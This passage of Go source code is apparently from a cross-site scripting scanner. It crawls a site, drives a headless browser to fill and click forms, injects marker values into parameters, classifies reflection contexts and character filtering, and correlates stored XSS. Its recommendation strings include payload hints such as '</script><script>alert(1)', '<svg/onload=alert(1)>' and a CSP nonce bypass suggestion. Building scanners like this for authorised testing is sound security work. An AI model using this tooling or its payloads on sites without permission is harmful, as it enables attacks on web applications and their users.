func (s *Scanner) dynamicDiscoverPage(worker *DynBrowserWorker, raw string) {
	if worker == nil || worker.page == nil {
		return
	}

	worker.mu.Lock()
	worker.scanner = s
	worker.currentSourceURL = raw
	worker.currentGETParams = map[string]map[string]bool{}
	worker.currentGETParamsMu = &sync.Mutex{}
	worker.mu.Unlock()

	page := worker.page
	getMap := worker.currentGETParams
	getMu := worker.currentGETParamsMu

	timeout := float64(s.dynamicTimeout.Milliseconds())
	if timeout <= 0 {
		timeout = 8000
	}

	s.debugf("[DYN OPEN] %s", raw)

	_, _ = page.Goto("about:blank", playwright.PageGotoOptions{
		WaitUntil: playwright.WaitUntilStateLoad,
		Timeout:   &timeout,
	})

	_, err := page.Goto(raw, playwright.PageGotoOptions{
		WaitUntil: playwright.WaitUntilStateDomcontentloaded,
		Timeout:   &timeout,
	})
	if err != nil {
		s.debugf("[DYN GOTO ERR] %s -> %v", raw, err)
		worker.mu.Lock()
		worker.currentSourceURL = ""
		worker.mu.Unlock()
		return
	}

	settle := float64(s.dynamicSettle.Milliseconds())
	if settle <= 0 {
		settle = 800
	}
	if settle > 1200 {
		settle = 1200
	}

	page.WaitForTimeout(settle)

	_, err = page.Evaluate(`() => {
		const marker = "dynrf";

		const fire = (el, name) => {
			try { el.dispatchEvent(new Event(name, { bubbles: true, cancelable: true })); } catch (e) {}
		};

		const mouse = (el, name) => {
			try {
				el.dispatchEvent(new MouseEvent(name, {
					bubbles: true,
					cancelable: true,
					view: window
				}));
			} catch (e) {}
		};

		const inputs = Array.from(document.querySelectorAll('input, textarea, select')).slice(0, 12);
		inputs.forEach((el, i) => {
			try {
				const tag = (el.tagName || '').toLowerCase();
				const type = ((el.getAttribute('type') || '') + '').toLowerCase();
				if (el.disabled) return;

				if (tag === 'select') {
					if (el.options && el.options.length > 0) {
						el.selectedIndex = Math.min(1, el.options.length - 1);
					}
				} else if (type === 'checkbox' || type === 'radio') {
					el.checked = true;
				} else if (
					type === 'hidden' ||
					type === 'file' ||
					type === 'password' ||
					type === 'submit' ||
					type === 'button'
				) {
					return;
				} else {
					el.value = marker + i;
				}

				fire(el, 'input');
				fire(el, 'change');
				fire(el, 'blur');
			} catch (e) {}
		});

		const clickables = Array.from(document.querySelectorAll(
			'a, button, summary, [onclick], [role="button"]'
		)).slice(0, 8);

		clickables.forEach((el) => {
			try { el.focus && el.focus(); } catch (e) {}
			mouse(el, 'mouseover');
			mouse(el, 'mousedown');
			mouse(el, 'mouseup');
			mouse(el, 'click');
		});

		try { window.scrollTo(0, document.body ? document.body.scrollHeight : 100000); } catch (e) {}
		return true;
	})`)
	if err != nil {
		s.debugf("[DYN EVAL ERR] %s -> %v", raw, err)
	}

	page.WaitForTimeout(settle)

	html, err := page.Content()
	if err != nil || html == "" {
		s.debugf("[DYN HTML ERR] %s -> %v", raw, err)
		worker.mu.Lock()
		worker.currentSourceURL = ""
		worker.mu.Unlock()
		return
	}

	doc, err := goquery.NewDocumentFromReader(strings.NewReader(html))
	if err != nil {
		s.debugf("[DYN DOC ERR] %s -> %v", raw, err)
		worker.mu.Lock()
		worker.currentSourceURL = ""
		worker.mu.Unlock()
		return
	}

	paramSet := map[string]bool{}

	for p := range s.extractFormParams(doc) {
		paramSet[p] = true
	}

	doc.Find("script").Each(func(_ int, sel *goquery.Selection) {
		if _, ok := sel.Attr("src"); ok {
			return
		}
		for p := range extractParamsFromJSText(sel.Text()) {
			paramSet[p] = true
		}
	})

	for jsURL := range extractExternalJSURLs(raw, doc, s.inScope) {
		for p := range s.fetchJSParams(jsURL) {
			paramSet[p] = true
		}
	}

	if u, err := neturl.Parse(page.URL()); err == nil {
		for k := range u.Query() {
			if validParamName(k) {
				paramSet[k] = true
			}
		}
	}

	getMu.Lock()
	for _, pm := range getMap {
		for p := range pm {
			paramSet[p] = true
		}
	}
	getMu.Unlock()

	if len(paramSet) > 0 {
		s.storePageParams(raw, paramSet)

		params := make([]string, 0, len(paramSet))
		for p := range paramSet {
			params = append(params, p)
		}
		params = dedupeStrings(params)

		s.enqueueTestTarget(TestTarget{
			Method: http.MethodGet,
			URL:    raw,
			Params: params,
		})
	}

	for _, fd := range s.extractFormDefs(raw, doc) {
		if strings.ToLower(fd.Method) == "post" && len(fd.Fields) > 0 {
			s.debugf("[DYN FORM POST] %s", fd.URL)
			s.storeRequestShape(
				http.MethodPost,
				fd.URL,
				fd.Fields,
				"dynamic-dom-form",
				raw,
				"application/x-www-form-urlencoded",
			)
		} else if strings.ToLower(fd.Method) == "get" && len(fd.Fields) > 0 {
			s.debugf("[DYN FORM GET] %s", fd.URL)

			m := map[string]bool{}
			for _, p := range fd.Fields {
				m[p] = true
			}
			s.storePageParams(fd.URL, m)

			s.enqueueTestTarget(TestTarget{
				Method: http.MethodGet,
				URL:    fd.URL,
				Params: fd.Fields,
			})
		}
	}

	s.debugf("[DYN DONE] %s", raw)

	worker.mu.Lock()
	worker.currentSourceURL = ""
	worker.mu.Unlock()
}

func shouldSkipDynamicPage(raw string) bool {
	u, err := neturl.Parse(raw)
	if err != nil {
		return true
	}

	p := strings.ToLower(u.Path)

	if shouldSkipCrawlAsset(raw) {
		return true
	}

	if strings.HasSuffix(p, "solutions.txt") {
		return true
	}

	return false
}
func (s *Scanner) shouldDynamicScan(raw string) bool {
	raw = cleanURL(raw)
	if raw == "" || shouldSkipCrawlAsset(raw) {
		return false
	}

	route := normalizeRoute(raw)

	s.muStore.Lock()
	params := append([]string{}, s.pageParams[route]...)
	s.muStore.Unlock()

	// already known to expose params
	if len(params) > 0 {
		return true
	}

	u, err := neturl.Parse(raw)
	if err != nil {
		return false
	}

	path := strings.ToLower(u.Path)
	host := strings.ToLower(u.Hostname())
	full := strings.ToLower(raw)

	score := 0

	// existing query string usually means worth testing dynamically
	if u.RawQuery != "" {
		score += 4
	}

	// dynamic-looking endpoints
	dynamicHints := []string{
		"search", "query", "filter", "find", "lookup", "sort",
		"api", "ajax", "fetch", "graphql", "rest", "json", "data",
		"view", "item", "product", "detail", "details", "list",
		"results", "result", "page", "load", "render", "preview",
		"comment", "message", "chat", "profile", "account", "login",
		"signup", "register", "post", "submit", "upload", "download",
		"redirect", "callback", "return", "next", "url", "link",
		"id", "cat", "category", "tag", "name", "q", "s", "ref",
	}

	for _, hint := range dynamicHints {
		if strings.Contains(path, hint) || strings.Contains(full, hint) {
			score += 2
		}
	}

	// common server-side endpoints
	extHints := []string{
		".php", ".jsp", ".asp", ".aspx", ".cgi", ".do", ".action",
		".json", ".xml",
	}
	for _, ext := range extHints {
		if strings.HasSuffix(path, ext) {
			score += 3
			break
		}
	}

	// URLs with multiple path segments are often worth trying
	segments := 0
	for _, seg := range strings.Split(strings.Trim(path, "/"), "/") {
		if seg != "" {
			segments++
		}
	}
	if segments >= 2 {
		score++
	}

	// de-prioritize obvious static / noisy paths
	skipHints := []string{
		"solutions.txt", ".txt", ".md", ".pdf", ".zip", ".rar",
		"/images/", "/img/", "/fonts/",
		"/css/",
	}
	for _, bad := range skipHints {
		if strings.Contains(path, bad) {
			score -= 5
		}
	}

	// root pages of a host are often useful entry points
	if path == "" || path == "/" {
		score += 1
	}

	// tiny extra signal for non-empty host/path sanity
	if host != "" && path != "" {
		score++
	}

	return score >= 3
}

func (s *Scanner) runDynamicDiscovery() {
	if !s.dynamicEnabled {
		return
	}

	s.muVisited.Lock()
	urls := append([]string{}, s.crawledURLs...)
	s.muVisited.Unlock()

	if len(urls) == 0 {
		return
	}

	seen := map[string]bool{}
	filtered := make([]string, 0, len(urls))

	for _, raw := range urls {
		raw = cleanURL(raw)
		if raw == "" || seen[raw] {
			continue
		}
		seen[raw] = true

		if !shouldSkipDynamicPage(raw) && s.shouldDynamicScan(raw) {
			filtered = append(filtered, raw)
		}
	}

	if len(filtered) == 0 {
		return
	}

	sectionRoots := []string{}
	leafPages := []string{}

	for _, raw := range filtered {
		l := strings.ToLower(raw)
		switch {
		case strings.Contains(l, "/rxss/get/") && !strings.HasSuffix(l, ".php"):
			sectionRoots = append(sectionRoots, raw)
		case strings.Contains(l, "/rxss/post/") && !strings.HasSuffix(l, ".php"):
			sectionRoots = append(sectionRoots, raw)
		case strings.Contains(l, "/rxss/dom/") && !strings.HasSuffix(l, ".php"):
			sectionRoots = append(sectionRoots, raw)
		default:
			leafPages = append(leafPages, raw)
		}
	}

	sort.SliceStable(sectionRoots, func(i, j int) bool {
		return strings.ToLower(sectionRoots[i]) < strings.ToLower(sectionRoots[j])
	})

	sort.SliceStable(leafPages, func(i, j int) bool {
		a := strings.ToLower(leafPages[i])
		b := strings.ToLower(leafPages[j])

		score := func(u string) int {
			score := 0

			if strings.Contains(u, "/rxss/get/") {
				score += 80
			}
			if strings.Contains(u, "/rxss/post/") {
				score += 60
			}
			if strings.Contains(u, "/rxss/dom/") {
				score += 40
			}
			if strings.HasSuffix(u, ".php") {
				score += 20
			}

			route := normalizeRoute(u)
			s.muStore.Lock()
			n := len(s.pageParams[route])
			s.muStore.Unlock()
			score += n * 10

			return score
		}

		sa := score(a)
		sb := score(b)
		if sa != sb {
			return sa > sb
		}
		return a < b
	})

	finalList := append(sectionRoots, leafPages...)

	s.printf("[*] Dynamic discovery on %d pages...\n", len(finalList))

	pw, err := playwright.Run()
	if err != nil {
		s.printf("[!] Dynamic discovery disabled: %v\n", err)
		return
	}
	defer pw.Stop()

	browser, err := pw.Chromium.Launch(playwright.BrowserTypeLaunchOptions{
		Headless: playwright.Bool(true),
	})
	if err != nil {
		s.printf("[!] Dynamic browser launch failed: %v\n", err)
		return
	}
	defer browser.Close()

	workerCount := 5
	if len(finalList) < workerCount {
		workerCount = len(finalList)
	}
	if workerCount <= 0 {
		workerCount = 1
	}

	pool, err := newDynBrowserPool(browser, workerCount, s.startURL, int(s.dynamicTimeout/time.Millisecond), s)
	if err != nil {
		s.printf("[!] Dynamic worker pool failed: %v\n", err)
		return
	}
	defer pool.Close()

	q := make(chan string, len(finalList))
	var wg sync.WaitGroup

	for i := 0; i < workerCount; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			for raw := range q {
				s.printf("[*] Dynamic page: %s\n", raw)
				worker := pool.Acquire()
				s.dynamicDiscoverPage(worker, raw)
				pool.Release(worker)
			}
		}()
	}

	for _, raw := range finalList {
		q <- raw
	}
	close(q)
	wg.Wait()
}

// ─────────────────────────────────────────────
//  Reflection testing helpers (Phase 2)
// ─────────────────────────────────────────────

func buildURL(parsed *neturl.URL, qs neturl.Values) string {
	cp := *parsed
	cp.RawQuery = qs.Encode()
	return cp.String()
}

func generateBulkReflectionURL(inputURL string, params []string) (string, map[string]string) {
	parsed, _ := neturl.Parse(inputURL)
	qs := parsed.Query()
	markerMap := map[string]string{}
	sortedParams := append([]string{}, params...)
	sort.Strings(sortedParams)
	for idx, p := range sortedParams {
		marker := fmt.Sprintf("%s%02dZ", BulkPrefix, idx+1)
		markerMap[p] = marker
		qs.Set(p, marker)
	}
	return buildURL(parsed, qs), markerMap
}

func generateMultiParamTestURL(inputURL string, payloads map[string]string) string {
	parsed, _ := neturl.Parse(inputURL)
	qs := parsed.Query()
	for p, payload := range payloads {
		qs.Set(p, payload)
	}
	return buildURL(parsed, qs)
}

func buildPackedPayload(marker string) string {
	var b strings.Builder
	for idx, ch := range specialChars {
		b.WriteString(fmt.Sprintf("%sC%02d%s", marker, idx, ch))
	}
	return b.String()
}

func extractSnippet(text string, idx, width int) string {
	start := idx - width
	if start < 0 {
		start = 0
	}
	end := idx + width
	if end > len(text) {
		end = len(text)
	}
	r := text[start:end]
	r = strings.ReplaceAll(r, "\n", `\\n`)
	r = strings.ReplaceAll(r, "\r", `\\r`)
	return r
}

func detectContexts(source, marker, sourceName string) []ContextHit {
	hits := []ContextHit{}
	start := 0
	for {
		idx := strings.Index(source[start:], marker)
		if idx == -1 {
			break
		}
		idx += start
		before := source[:idx]
		snippet := extractSnippet(source, idx, 120)
		context := "html_body"
		switch {
		case strings.Contains(before, "<!--") && !strings.HasSuffix(before, "-->") && htmlCommentRe.MatchString(before):
			context = "html_comment"
		case scriptBlockRe.MatchString(before):
			if jsDoubleRe.MatchString(before) {
				context = "js_string_double_quote"
			} else if jsSingleRe.MatchString(before) {
				context = "js_string_single_quote"
			} else {
				context = "script_block"
			}
		case htmlAttrDqRe.MatchString(before):
			context = "html_attr_double_quote"
		case htmlAttrSqRe.MatchString(before):
			context = "html_attr_single_quote"
		case htmlAttrUqRe.MatchString(before):
			context = "html_attr_unquoted"
		case urlContextRe.MatchString(before):
			context = "url_context"
		}
		hits = append(hits, ContextHit{Context: context, Source: sourceName, Snippet: snippet})
		start = idx + len(marker)
	}
	return dedupeContextHits(hits)
}

func dedupeContextHits(hits []ContextHit) []ContextHit {
	seen := map[string]bool{}
	out := []ContextHit{}
	for _, h := range hits {
		key := h.Context + "|" + h.Source + "|" + h.Snippet
		if seen[key] {
			continue
		}
		seen[key] = true
		out = append(out, h)
	}
	return out
}

func pickPrimaryContext(contexts []string) string {
	priority := []string{
		"script_block", "js_string_double_quote", "js_string_single_quote",
		"html_attr_double_quote", "html_attr_single_quote", "html_attr_unquoted",
		"url_context", "html_comment", "html_body",
	}
	set := map[string]bool{}
	for _, c := range contexts {
		set[c] = true
	}
	for _, p := range priority {
		if set[p] {
			return p
		}
	}
	if len(contexts) > 0 {
		return contexts[0]
	}
	return ""
}

func attributeType(attr string) string {
	if attr == "" {
		return ""
	}
	a := strings.ToLower(attr)
	switch {
	case eventAttributes[a] || strings.HasPrefix(a, "on"):
		return "event"
	case urlAttributes[a]:
		return "url"
	case styleAttributes[a]:
		return "style"
	case srcdocAttributes[a]:
		return "srcdoc"
	case plainAttributes[a]:
		return "plain"
	default:
		return "unknown"
	}
}

func detectQuoteTypeFromSnippet(snippet, marker string) string {
	idx := strings.Index(snippet, marker)
	if idx == -1 {
		return ""
	}
	left := snippet[:idx]
	if regexp.MustCompile(`(?is)=\s*"[^"]*$`).MatchString(left) {
		return "double"
	}
	if regexp.MustCompile(`(?is)=\s*'[^']*$`).MatchString(left) {
		return "single"
	}
	if regexp.MustCompile(`(?is)=\s*[^'"\s>]*$`).MatchString(left) {
		return "unquoted"
	}
	return ""
}

func extractSinkCandidates(source, marker, sourceName string) []SinkCandidate {
	out := []SinkCandidate{}
	start := 0
	for {
		idx := strings.Index(source[start:], marker)
		if idx == -1 {
			break
		}
		idx += start
		st := idx - 250
		if st < 0 {
			st = 0
		}
		ed := idx + 250
		if ed > len(source) {
			ed = len(source)
		}
		snippet := strings.ReplaceAll(strings.ReplaceAll(source[st:ed], "\n", `\\n`), "\r", `\\r`)
		beforeStart := idx - 400
		if beforeStart < 0 {
			beforeStart = 0
		}
		before := source[beforeStart : idx+len(marker)]

		candidate := SinkCandidate{Source: sourceName, Snippet: snippet}
		if m := tagMatchRe.FindStringSubmatch(before); m != nil {
			candidate.Tag = strings.ToLower(m[1])
		}
		if m := attrMatchRe.FindStringSubmatch(before); m != nil {
			candidate.Attribute = strings.ToLower(m[1])
			candidate.AttributeType = attributeType(candidate.Attribute)
			candidate.QuoteType = detectQuoteTypeFromSnippet(snippet, marker)
		}
		out = append(out, candidate)
		start = idx + len(marker)
	}
	return out
}

func extractCSPBlocked(body string) bool {
	lower := strings.ToLower(body)
	return strings.Contains(lower, "content-security-policy") && strings.Contains(lower, "blocked")
}

func recommendationForSink(best *SinkCandidate, blockedByCSP bool) string {
	if blockedByCSP {
		return "CSP active – try nonce bypass or alternative sinks"
	}
	if best == nil {
		return "no high-value sink found – try different payloads"
	}
	switch best.AttributeType {
	case "event":
		return "event-handler sink – try JS execution payload"
	case "url":
		return "URL sink – try javascript: or data: scheme"
	case "style":
		return "style sink – try CSS expression or url()"
	}
	switch best.Tag {
	case "script":
		return "inside <script> – try </script><script>alert(1)"
	case "textarea", "title":
		return "tag breakout needed – try </tag><svg/onload=..."
	}
	if strings.Contains(strings.ToLower(best.Snippet), "<!--") {
		return "inside HTML comment – try --> to break out"
	}
	return "html_body context – try <svg/onload=alert(1)>"
}

func likelyXSSFromSink(best *SinkCandidate, path ReflectionPathInfo) bool {
	if best == nil {
		return false
	}
	if best.AttributeType == "event" || best.Tag == "script" {
		return true
	}
	if path.RawReflection && (best.AttributeType == "url" || best.QuoteType != "") {
		return true
	}
	return false
}

// ─────────────────────────────────────────────
//  testPage – Phase 2 reflection worker
// ─────────────────────────────────────────────

func (s *Scanner) testPage(inputURL string, params []string) *PageResult {
	s.muTested.Lock()
	key := normalizeRoute(inputURL) + "|" + strings.Join(dedupeStrings(params), ",")
	if s.testedPages[key] {
		s.muTested.Unlock()
		return nil
	}
	s.testedPages[key] = true
	s.muTested.Unlock()

	s.muStore.Lock()
	s.totalBaseTestURLsTested++
	s.totalParametersTested += len(params)
	s.muStore.Unlock()

	bulkURL, markerMap := generateBulkReflectionURL(inputURL, params)
	_, bulkBody, err := s.safeGet(bulkURL)
	if err != nil {
		return nil
	}

	reflectedNow := []string{}
	result := &PageResult{
		URL:           inputURL,
		BaseTestURL:   bulkURL,
		RequestMethod: http.MethodGet,
		Reflected:     false,
		Results:       []ParamResult{},
	}

	for _, param := range params {
		marker, ok := markerMap[param]
		if !ok || !strings.Contains(bulkBody, marker) {
			continue
		}

		contexts, primaryContext, sourceSnippet := detectReflectionContext(bulkBody, marker)
		sinks := detectSinkCandidates(bulkBody, marker)

		packedMarker := fmt.Sprintf("P%02d", len(result.Results)+1)
		packedPayload := buildPackedPayload(packedMarker)
		packedURL := replaceParamValue(bulkURL, param, encodeForQueryValue(packedPayload))
		_, packedBody, _ := s.safeGet(packedURL)

		packedDOM := ""
		finalText := packedBody + "\\n" + packedDOM

		statuses := buildCharStatuses(packedBody, packedDOM, finalText, packedMarker)
		allowed, blocked, converted := splitCharBuckets(statuses)

		reflectedNow = append(reflectedNow, param)

		result.Results = append(result.Results, ParamResult{
			Param:     param,
			Reflected: true,
			Contexts:  contexts,
			ContextHits: []ContextHit{{
				Context: primaryContext,
				Source:  "raw_response",
				Snippet: sourceSnippet,
			}},
			PrimaryContext: primaryContext,
			SinkCandidates: sinks,
			ReflectionPath: ReflectionPathInfo{
				RawReflection:       true,
				DOMReflection:       false,
				NormalizedByBrowser: false,
				HTMLToDOMChanged:    false,
			},
			CharStatuses:           statuses,
			Allowed:                allowed,
			Blocked:                blocked,
			Converted:              converted,
			Count:                  map[string]int{"allowed": len(allowed), "blocked": len(blocked), "converted": len(converted)},
			SourceSnippet:          sourceSnippet,
			FinalDOMSnippet:        sourceSnippet,
			BlockedByCSP:           false,
			LikelyXSS:              false,
			LikelyFalsePositive:    false,
			ManualReviewNeeded:     true,
			NextTestRecommendation: "Manual review recommended: candidate reflection needs validation.",
		})
	}

	sort.Strings(reflectedNow)
	if len(reflectedNow) == 0 {
		return nil
	}

	result.Reflected = true
	result.ReflectedParams = reflectedNow

	s.muStore.Lock()
	s.totalReflectedPages++
	s.totalReflectedParameters += len(reflectedNow)
	s.muStore.Unlock()

	return result
}

func (s *Scanner) testPostRequest(target TestTarget) *PageResult {
	vals := neturl.Values{}
	markerMap := map[string]string{}

	for i, p := range target.Params {
		marker := fmt.Sprintf("RF%02dZ", i+1)
		vals.Set(p, marker)
		markerMap[p] = marker
	}

	body, _, err := s.doPost(target.URL, vals)
	if err != nil {
		return nil
	}

	result := &PageResult{
		URL:           target.URL,
		BaseTestURL:   target.URL,
		RequestMethod: http.MethodPost,
		Reflected:     false,
		Results:       []ParamResult{},
	}

	reflected := []string{}

	for _, p := range target.Params {
		marker := markerMap[p]
		if !strings.Contains(body, marker) {
			continue
		}

		contexts, primaryContext, sourceSnippet := detectReflectionContext(body, marker)
		sinks := detectSinkCandidates(body, marker)

		packedMarker := fmt.Sprintf("P%02d", len(result.Results)+1)
		packedVals := neturl.Values{}
		for _, name := range target.Params {
			packedVals.Set(name, vals.Get(name))
		}
		packedVals.Set(p, buildPackedPayload(packedMarker))

		packedBody, _, _ := s.doPost(target.URL, packedVals)
		packedDOM := ""
		finalText := packedBody + "\n" + packedDOM

		statuses := buildCharStatuses(packedBody, packedDOM, finalText, packedMarker)
		allowed, blocked, converted := splitCharBuckets(statuses)

		reflected = append(reflected, p)

		result.Results = append(result.Results, ParamResult{
			Param:     p,
			Reflected: true,
			Contexts:  contexts,
			ContextHits: []ContextHit{{
				Context: primaryContext,
				Source:  "raw_response",
				Snippet: sourceSnippet,
			}},
			PrimaryContext: primaryContext,
			SinkCandidates: sinks,
			ReflectionPath: ReflectionPathInfo{
				RawReflection:       true,
				DOMReflection:       false,
				NormalizedByBrowser: false,
				HTMLToDOMChanged:    false,
			},
			CharStatuses:           statuses,
			Allowed:                allowed,
			Blocked:                blocked,
			Converted:              converted,
			Count:                  map[string]int{"allowed": len(allowed), "blocked": len(blocked), "converted": len(converted)},
			SourceSnippet:          sourceSnippet,
			FinalDOMSnippet:        sourceSnippet,
			BlockedByCSP:           false,
			LikelyXSS:              false,
			LikelyFalsePositive:    false,
			ManualReviewNeeded:     true,
			NextTestRecommendation: "Manual review recommended: unknown sink type.",
		})
	}

	sort.Strings(reflected)
	if len(reflected) == 0 {
		return nil
	}

	result.Reflected = true
	result.ReflectedParams = reflected

	s.muStore.Lock()
	s.totalBaseTestURLsTested++
	s.totalParametersTested += len(target.Params)
	s.totalReflectedPages++
	s.totalReflectedParameters += len(reflected)
	s.muStore.Unlock()

	return result
}

func firstNonEmpty(values ...string) string {
	for _, v := range values {
		if strings.TrimSpace(v) != "" {
			return v
		}
	}
	return ""
}

func (s *Scanner) runStoredDiscovery() {
	s.muStore.Lock()
	if len(s.postShapes) == 0 {
		s.muStore.Unlock()
		return
	}
	shapes := make([]*PostRequestShape, 0, len(s.postShapes))
	for _, shape := range s.postShapes {
		if shape == nil || isLogoutLikeURL(shape.URL) || len(shape.Fields) == 0 {
			continue
		}
		cp := *shape
		shapes = append(shapes, &cp)
	}
	s.muStore.Unlock()

	candidatePages := s.htmlPagesForReplay()
	if len(candidatePages) == 0 || len(shapes) == 0 {
		return
	}

	sort.Slice(shapes, func(i, j int) bool {
		return shapes[i].URL < shapes[j].URL
	})

	workers := s.storedWorkers
	if workers <= 0 {
		workers = 10
	}
	s.printf("[*] Stored XSS correlation on %d POST targets across %d pages with %d page workers...\n", len(shapes), len(candidatePages), workers)

	markerRefs := make(map[string]storedSeedRef)
	for _, shape := range shapes {
		for marker, ref := range s.seedStoredTarget(shape) {
			markerRefs[marker] = ref
		}
	}
	if len(markerRefs) == 0 {
		s.printf("[*] Stored XSS correlation complete: 0 findings\n")
		return
	}

	pageCh := make(chan string, len(candidatePages))
	findingsCh := make(chan StoredFinding, 128)
	var wg sync.WaitGroup

	for i := 0; i < workers; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			for pageURL := range pageCh {
				bodyResp, body, err := s.safeGet(pageURL)
				if err != nil || bodyResp == nil {
					continue
				}
				if bodyResp.StatusCode >= 400 || !responseIsHTML(bodyResp) {
					continue
				}
				matches := extractStoredMarkers(body)
				if len(matches) == 0 {
					continue
				}
				for _, marker := range matches {
					ref, ok := markerRefs[marker]
					if !ok {
						continue
					}
					findingsCh <- StoredFinding{
						SourceURL:   ref.SourceURL,
						SubmitURL:   ref.SubmitURL,
						SinkURL:     pageURL,
						Param:       ref.Param,
						Marker:      marker,
						Method:      ref.Method,
						SourcePages: append([]string{}, ref.SourcePages...),
						Snippet:     markerSnippet(body, marker, 160),
						Kind:        "stored",
					}
				}
			}
		}()
	}

	for _, page := range candidatePages {
		pageCh <- page
	}
	close(pageCh)
	go func() {
		wg.Wait()
		close(findingsCh)
	}()

	found := make([]StoredFinding, 0)
	seen := make(map[string]bool)
	for item := range findingsCh {
		key := item.SubmitURL + "|" + item.SinkURL + "|" + item.Param
		if seen[key] {
			continue
		}
		seen[key] = true
		found = append(found, item)
	}

	sort.Slice(found, func(i, j int) bool {
		if found[i].SinkURL != found[j].SinkURL {
			return found[i].SinkURL < found[j].SinkURL
		}
		if found[i].SubmitURL != found[j].SubmitURL {
			return found[i].SubmitURL < found[j].SubmitURL
		}
		return found[i].Param < found[j].Param
	})

	s.muStore.Lock()
	s.storedFindings = found
	s.muStore.Unlock()

	if len(found) == 0 {
		s.printf("[*] Stored XSS correlation complete: 0 findings\n")
		return
	}

	s.printf("[*] Stored XSS correlation complete: %d findings\n", len(found))
	for _, f := range found {
		s.printf("[STORED] source=%s submit=%s sink=%s param=%s\n", f.SourceURL, f.SubmitURL, f.SinkURL, f.Param)
	}
}

func (s *Scanner) testWorker() {
	for target := range s.testQ {
		var result *PageResult
		if strings.ToUpper(target.Method) == http.MethodGet {
			result = s.testPage(target.URL, target.Params)
		} else {
			result = s.testPostRequest(target)
		}
		if result != nil && result.Reflected {
			s.muStore.Lock()
			s.results = append(s.results, *result)
			s.muStore.Unlock()
		}
		s.wgTest.Done()
	}
}

func (s *Scanner) crawlWorker() {
	for item := range s.crawlQ {
		s.crawlOne(item.URL, item.Depth)
	}
}

func (s *Scanner) run() {
	for i := 0; i < s.crawlWorkers; i++ {
		go s.crawlWorker()
	}
	for i := 0; i < s.testWorkers; i++ {
		go s.testWorker()
	}
	s.wgCrawl.Add(1)
	s.crawlQ <- crawlItem{URL: s.startURL, Depth: 0}
	s.wgCrawl.Wait()
	close(s.crawlQ)
	s.runDynamicDiscovery()
	s.wgTest.Wait()
	s.runStoredDiscovery()
	close(s.testQ)
}

func (s *Scanner) buildSummary() Summary {
	return Summary{
		URLsFound:           s.totalURLsFound,
		BaseTestURLsTested:  s.totalBaseTestURLsTested,
		ParametersTested:    s.totalParametersTested,
		ReflectedPages:      s.totalReflectedPages,
		ReflectedParameters: s.totalReflectedParameters,
	}
}

func (s *Scanner) saveJSON(filename string) error {
	if strings.TrimSpace(filename) == "" {
		filename = "site.json"
	}

	out := scanOutput{
		Summary:        s.buildSummary(),
		Results:        s.results,
		StoredFindings: s.storedFindings,
	}

	f, err := os.Create(filename)
	if err != nil {
		return err
	}
	defer f.Close()

	enc := json.NewEncoder(f)
	enc.SetEscapeHTML(false)
	enc.SetIndent("", "  ")
	return enc.Encode(out)
}

func snippetAround(body, marker string, radius int) string {
	if radius <= 0 {
		radius = 120
	}
	idx := strings.Index(body, marker)
	if idx == -1 {
		return ""
	}
	start := idx - radius
	if start < 0 {
		start = 0
	}
	end := idx + len(marker) + radius
	if end > len(body) {
		end = len(body)
	}
	return body[start:end]
}

func uniqueAppend(dst []string, vals ...string) []string {
	seen := make(map[string]struct{}, len(dst))
	for _, v := range dst {
		seen[v] = struct{}{}
	}
	for _, v := range vals {
		v = strings.TrimSpace(v)
		if v == "" {
			continue
		}
		if _, ok := seen[v]; ok {
			continue
		}
		seen[v] = struct{}{}
		dst = append(dst, v)
	}
	return dst
}

func detectReflectionContext(body, marker string) ([]string, string, string) {
	if body == "" || marker == "" {
		return nil, "", ""
	}

	idx := strings.Index(body, marker)
	if idx == -1 {
		return nil, "", ""
	}

	snippet := snippetAround(body, marker, 180)
	left := body[:idx]

	contexts := make([]string, 0, 4)
	primary := "html_text"

	switch {
	case htmlCommentRe.MatchString(left):
		contexts = uniqueAppend(contexts, "html_comment")
		primary = "html_comment"

	case scriptBlockRe.MatchString(left):
		switch {
		case jsDoubleRe.MatchString(left):
			contexts = uniqueAppend(contexts, "javascript_string_double")
			primary = "javascript_string_double"
		case jsSingleRe.MatchString(left):
			contexts = uniqueAppend(contexts, "javascript_string_single")
			primary = "javascript_string_single"
		default:
			contexts = uniqueAppend(contexts, "javascript")
			primary = "javascript"
		}

	case htmlAttrDqRe.MatchString(left):
		contexts = uniqueAppend(contexts, "html_attribute_double")
		primary = "html_attribute_double"

	case htmlAttrSqRe.MatchString(left):
		contexts = uniqueAppend(contexts, "html_attribute_single")
		primary = "html_attribute_single"

	case htmlAttrUqRe.MatchString(left):
		contexts = uniqueAppend(contexts, "html_attribute_unquoted")
		primary = "html_attribute_unquoted"

	default:
		contexts = uniqueAppend(contexts, "html_text")
		primary = "html_text"
	}

	if urlContextRe.MatchString(left) {
		contexts = uniqueAppend(contexts, "url_attribute")
		if primary == "html_attribute_double" || primary == "html_attribute_single" || primary == "html_attribute_unquoted" {
			primary = "url_attribute"
		}
	}

	return contexts, primary, snippet
}

func charStatusInText(text, marker string, idx int, ch string) string {
	tokenPrefix := fmt.Sprintf("%sC%02d", marker, idx)
	rawToken := tokenPrefix + ch

	if strings.Contains(text, rawToken) {
		return "allowed"
	}
	if encs, ok := commonConversions[ch]; ok {
		for _, enc := range encs {
			if strings.Contains(text, tokenPrefix+enc) {
				return "escaped_html"
			}
		}
	}
	if tokenPrefix+fmt.Sprintf("&#%d;", []rune(ch)[0]) != tokenPrefix {
		dec := fmt.Sprintf("&#%d;", []rune(ch)[0])
		hexLower := fmt.Sprintf("&#x%x;", []rune(ch)[0])
		hexUpper := fmt.Sprintf("&#x%X;", []rune(ch)[0])
		for _, enc := range []string{dec, hexLower, hexUpper} {
			if strings.Contains(text, tokenPrefix+enc) {
				return "decoded_once"
			}
		}
	}
	if strings.Contains(text, tokenPrefix) && !strings.Contains(text, rawToken) {
		return "stripped"
	}
	if strings.Count(text, tokenPrefix+ch) > 1 {
		return "duplicated"
	}
	code := []rune(ch)[0]
	if strings.Contains(text, tokenPrefix+fmt.Sprintf("%%%02X", code)) || strings.Contains(text, tokenPrefix+fmt.Sprintf("%%%02x", code)) {
		return "escaped_url"
	}
	if strings.Contains(text, tokenPrefix+`\\`+ch) {
		return "escaped_js"
	}
	return "blocked"
}

func buildCharStatuses(rawText, domText, finalText, marker string) []CharStatus {
	out := make([]CharStatus, 0, len(specialChars))
	for idx, ch := range specialChars {
		out = append(out, CharStatus{
			Char:        ch,
			RawStatus:   charStatusInText(rawText, marker, idx, ch),
